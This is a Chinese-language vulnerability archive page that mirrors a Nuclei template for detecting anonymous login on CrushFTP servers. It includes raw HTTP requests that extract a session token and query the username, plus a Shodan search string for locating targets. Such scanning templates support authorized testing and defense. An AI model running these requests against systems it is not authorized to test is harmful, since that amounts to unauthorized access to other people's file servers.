---
title: 'crushftp-anonymous-login: CrushFTP - Anonymous Login'
cve: ''
severity: 高危
type: ''
vendor: crushftp
product: crushftp
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-anonymous-login.yaml
biupoc_url: https://poc.biu.life/ti/hc85Q-EoCeL6WYMVY9LXryVdaynxouIn_4ytVdUsB75-wIdbTvnehoYMGUM4lcbAUlno67HNig3Sq37PnuGcfF4
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-anonymous-login.yaml
- https://s4e.io/tools/crushftp-anonymous-login-scanner
- https://www.crushftp.com/crush10wiki/Wiki.jsp?page=User%20Manager
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=Login%20Page
- https://projectdiscovery.io/blog/crushftp-authentication-bypass
- https://projectdiscovery.io/blog/crushftp-rce
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=CompromiseJuly2025
---

# crushftp-anonymous-login: CrushFTP - Anonymous Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hc85Q-EoCeL6WYMVY9LXryVdaynxouIn_4ytVdUsB75-wIdbTvnehoYMGUM4lcbAUlno67HNig3Sq37PnuGcfF4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：crushftp
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CrushFTP Anonymous login credentials were discovered.

## PoC

```yaml
id: crushftp-anonymous-login

info:
  name: CrushFTP - Anonymous Login
  author: pussycat0x
  severity: high
  description: |
    CrushFTP Anonymous login credentials were discovered.
  classification:
    cpe: cpe:2.3:a:crushftp:crushftp:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: crushftp
    product: crushftp
    shodan-query: html:"CrushFTP"
  tags: default-logins,anonymous,crushftp,default-login,vuln

http:
  - raw:
      - |
        GET /WebInterface/ HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /WebInterface/function/ HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        command=getUsername&random=0.4186510822713485&c2f={{auth}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "<username>anonymous</username>"

      - type: word
        part: header_2
        words:
          - "text/xml"

    extractors:
      - type: regex
        name: auth
        internal: true
        part: header_1
        group: 1
        regex:
          - 'currentAuth=([0-9a-zA-Z]+)'
# digest: 4a0a00473045022100cc90246c1be7c6fb35237bc7d965de03e0f0ceb3cd7d7006baaceeba35d7791f02200bdb23ebfcd130844b0db7799fded2374f98489407af6f52f5c982376400f6e7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crushftp-anonymous-login-crushftp-anonymous-login.yaml`](../../pocs/2025/2025_crushftp-anonymous-login-crushftp-anonymous-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-anonymous-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-anonymous-login.yaml
- https://s4e.io/tools/crushftp-anonymous-login-scanner
- https://www.crushftp.com/crush10wiki/Wiki.jsp?page=User%20Manager
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=Login%20Page
- https://projectdiscovery.io/blog/crushftp-authentication-bypass
- https://projectdiscovery.io/blog/crushftp-rce
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=CompromiseJuly2025
